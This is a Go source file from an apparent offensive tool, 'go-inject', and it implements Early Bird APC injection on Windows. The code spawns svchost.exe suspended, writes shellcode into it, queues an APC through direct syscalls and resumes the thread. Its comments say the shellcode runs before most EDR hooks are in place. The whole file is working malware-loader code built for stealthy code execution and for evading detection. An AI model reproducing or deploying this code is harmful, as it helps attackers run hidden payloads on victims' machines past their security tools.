//go:build windows

package injector

import (
	"fmt"
	"go-inject/internal/winsys"
	"syscall"
	"unsafe"
)

// PROCESS_INFORMATION and STARTUPINFOW for CreateProcessW.
type processInformation struct {
	hProcess    uintptr
	hThread     uintptr
	dwProcessID uint32
	dwThreadID  uint32
}

type startupInfoW struct {
	cb              uint32
	_               [4]byte
	lpReserved      uintptr
	lpDesktop       uintptr
	lpTitle         uintptr
	dwX             uint32
	dwY             uint32
	dwXSize         uint32
	dwYSize         uint32
	dwXCountChars   uint32
	dwYCountChars   uint32
	dwFillAttribute uint32
	dwFlags         uint32
	wShowWindow     uint16
	cbReserved2     uint16
	_               [4]byte
	lpReserved2     uintptr
	hStdInput       uintptr
	hStdOutput      uintptr
	hStdError       uintptr
}

// injectEarlyBird implements Early Bird APC injection:
//  1. Spawn a sacrificial process in a suspended state (CREATE_SUSPENDED)
//  2. Allocate RW in the new process, write shellcode, flip to RX
//  3. Queue an APC to the main thread pointing at the shellcode
//  4. Resume the main thread — the APC fires before the EP, executing shellcode
//
// The process runs shellcode before the Windows loader has called any DLL
// entry points, so most EDR hooks aren't in place yet.
func injectEarlyBird(sc []byte, opts Options) error {
	sacrifice := opts.SacrificeProc
	if sacrifice == "" {
		sacrifice = `C:\Windows\System32\svchost.exe`
	}

	procW, err := syscall.UTF16PtrFromString(sacrifice)
	if err != nil {
		return fmt.Errorf("UTF16PtrFromString: %w", err)
	}

	var si startupInfoW
	si.cb = uint32(unsafe.Sizeof(si))
	var pi processInformation

	const createSuspended = 0x00000004
	r, _, e := procCreateProcessW.Call(
		uintptr(unsafe.Pointer(procW)), // lpApplicationName
		0,                              // lpCommandLine
		0,                              // lpProcessAttributes
		0,                              // lpThreadAttributes
		0,                              // bInheritHandles
		createSuspended,                // dwCreationFlags
		0,                              // lpEnvironment
		0,                              // lpCurrentDirectory
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	if r == 0 {
		return fmt.Errorf("CreateProcessW(%s): %v", sacrifice, e)
	}
	defer closeHandle(pi.hProcess)
	defer closeHandle(pi.hThread)

	addr, err := allocWriteProtect(pi.hProcess, sc)
	zero(sc)
	if err != nil {
		// Kill the suspended process before returning
		procTerminateProcess, _ := syscall.LoadDLL("kernel32.dll")
		if tp, err2 := procTerminateProcess.FindProc("TerminateProcess"); err2 == nil {
			tp.Call(pi.hProcess, 1)
		}
		return err
	}

	// Queue APC to the main thread (it's alertable from the moment it's created)
	st := winsys.DoSyscall(winsys.SSNNtQueueApcThread,
		pi.hThread,
		addr, // ApcRoutine
		addr, // ApcArgument1
		0, 0,
		0, 0, 0, 0, 0, 0)
	if st != 0 {
		return fmt.Errorf("NtQueueApcThread: 0x%08x", st)
	}

	// Resume the main thread — APC fires before EP, executing shellcode
	st = winsys.DoSyscall(winsys.SSNNtResumeThread,
		pi.hThread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
	if st != 0 {
		return fmt.Errorf("NtResumeThread: 0x%08x", st)
	}
	return nil
}
